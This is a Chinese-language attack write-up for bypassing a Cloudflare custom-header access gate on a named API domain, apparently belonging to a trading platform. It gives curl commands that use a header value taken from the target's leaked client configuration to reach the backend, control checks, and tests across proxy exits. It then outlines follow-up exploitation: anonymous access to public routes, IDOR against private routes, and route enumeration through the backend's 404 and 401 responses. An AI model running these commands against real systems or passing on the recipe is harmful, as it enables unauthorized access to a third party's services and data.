## 场景与判据

目标是一个 Cloudflare 前置的 API ingress 域名，裸请求（任意路径、任意方法）统一返回：

```
HTTP/2 403
content-type: text/plain
content-length: 3
server: cloudflare
cf-ray: ...
body: 403
```

关键特征：**响应里没有任何应用层头**（没有 `x-trace-id` / `api-path` / `set-cookie` / 业务 JSON），说明请求根本没到源站，是边缘规则在拦。这类 3 字节 403 不要当成"IP 被封"或"站点下线"，先怀疑是自定义头门禁。

## 前置条件

- 目标域名解析到 Cloudflare（`server: cloudflare` + `cf-ray`）。
- 无需任何凭据 / Cookie / token。
- 无需特定出口 IP（实测直连与多个境外代理出口结果一致）。
- 头名必须**全小写** `check_agent`，值必须**精确** `app_traffic`；大小写变体和其他值全部无效。

## 复现步骤

### 0) 建基线：确认门禁存在

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  'https://app.bitradex.mobi/v1/app/public/app-info/versions'
# 期望：HTTP/2 403，content-length: 3，body "403"，仅 server: cloudflare
```

### 1) 加头翻转 403 → 200

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" \
  -H 'check_agent: app_traffic' \
  -D - \
  'https://app.bitradex.mobi/v1/app/public/app-info/versions'
# 期望：HTTP/2 200，content-type: application/json
# 响应头出现 x-trace-id / api-path: /public/app-info/versions
# body {"code":0,"msg":"Success.","data":[{"client":"android-google-play","version":"1.3.5",...}],"ts":...}
```

`x-trace-id` 与 `api-path` 是后端网关生成的应用层头，出现它们才能证明 200 不是边缘伪造的。

### 2) 阴性/阳性对照（判断是否进入应用层）

```bash
# a) private 路由无 token：应返回应用层 401，而不是边缘 403
curl -sk --noproxy '*' -A "$UA" -H 'check_agent: app_traffic' \
  'https://app.bitradex.mobi/v1/user/getUserInfoByIds/84026530883'
# 期望 200 {"code":401,"msg":"Token expire.",...}

# b) 随机路径：应返回后端 404（Spring/WebFlux JSON + requestId），证明已穿透边缘
curl -sk --noproxy '*' -A "$UA" -H 'check_agent: app_traffic' \
  'https://app.bitradex.mobi/v1/__artx_nonexistent_13693'
# 期望 404 {"timestamp":"...","path":"/v1/__artx_nonexistent_13693","status":404,"error":"Not Found","requestId":"..."}
```

判据三条同时成立才算打通：
1. 裸请求 403 且 `content-length: 3`、无应用头；
2. 加 `check_agent: app_traffic` 后 200 且出现 `x-trace-id` / `api-path`；
3. private 路径返回应用层 401、随机路径返回后端 404（而非边缘 403）。

### 3) 头名/值严格性验证（防止误报）

逐个替换：`web_traffic`、`app`、`APP_TRAFFIC`、`Check-Agent`（大写头名）——全部应仍为 403；只加 UA 不加头也应 403。若其中任一也返回 200，说明不是该头门禁，判据不成立。

### 4) 出口无关性验证

```bash
for P in $PROXY1 $PROXY2; do
  curl -sk -x "$P" -A "$UA" -H 'check_agent: app_traffic' \
    -o /dev/null -w "$P %{http_code}\n" \
    'https://app.bitradex.mobi/v1/app/public/app-info/versions'
done
```

直连 + 至少 2 个不同境外出口均 200，才能排除"IP 白名单/被单独放行"的误判。

## 后续利用面

门禁打开后，该 ingress 的整个路由表对匿名请求可达，逐路由只需应对业务层鉴权：

- `/v1/<service>/public/**`：通常直接出业务数据（本例 app-info/versions 无鉴权）。
- `/v1/<service>/private/**`：无 token 返回 `{"code":401,"msg":"Token expire."}`，说明只是应用鉴权挡住，可继续用"匿名可达接口 + 参数/IDOR"思路打。
- 未知路径：Spring/WebFlux 404 + `requestId`，可作为路由枚举 oracle（404 = 不存在，401 = 存在且需鉴权，其他 code = 存在且可达）。
- `api-path` 响应头会回显实际命中的后端路径，便于校准网关改写规则。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 加头仍 403 | 头名大小写不对（HTTP/2 传输层会小写化，但某些客户端/代理会改写）；值是别的（web_traffic/app）；头没真正发出（被本地代理剥掉） |
| 加头仍 403 但换了出口就通 | 目标真正做的是 IP 白名单，不是头门禁 |
| 加头 200 但没有 `x-trace-id` | 边缘直接回了静态 200/伪 200，未到源站，需用随机路径 404 再确认 |
| 偶发 403/444 | Cloudflare 对该 UA/路径有额外规则；换浏览器 UA、降低频率、直连（`--noproxy '*'`） |
| 504 / 40s 超时 | 已到应用层但后端慢/挂，说明门禁已过，取更轻的 public 路径复测 |

## 方法论迁移

遇到任何"裸请求恒 403、body 仅 3 字节、只有 server: cloudflare"的域名：
1. 先从目标泄露的客户端配置/公开仓库（本例为公开 GitHub 的客户端自动化配置 prod 段）里找 ingress 域名和可能的自定义头；
2. 对候选头名做小字典 × 精确值枚举，头名大小写各试一遍；
3. 用"响应是否出现应用层 trace/业务头 + 随机路径后端 404"三重证据确认不是边缘伪造响应；
4. 最后换出口复测，排除 IP 白名单误判。
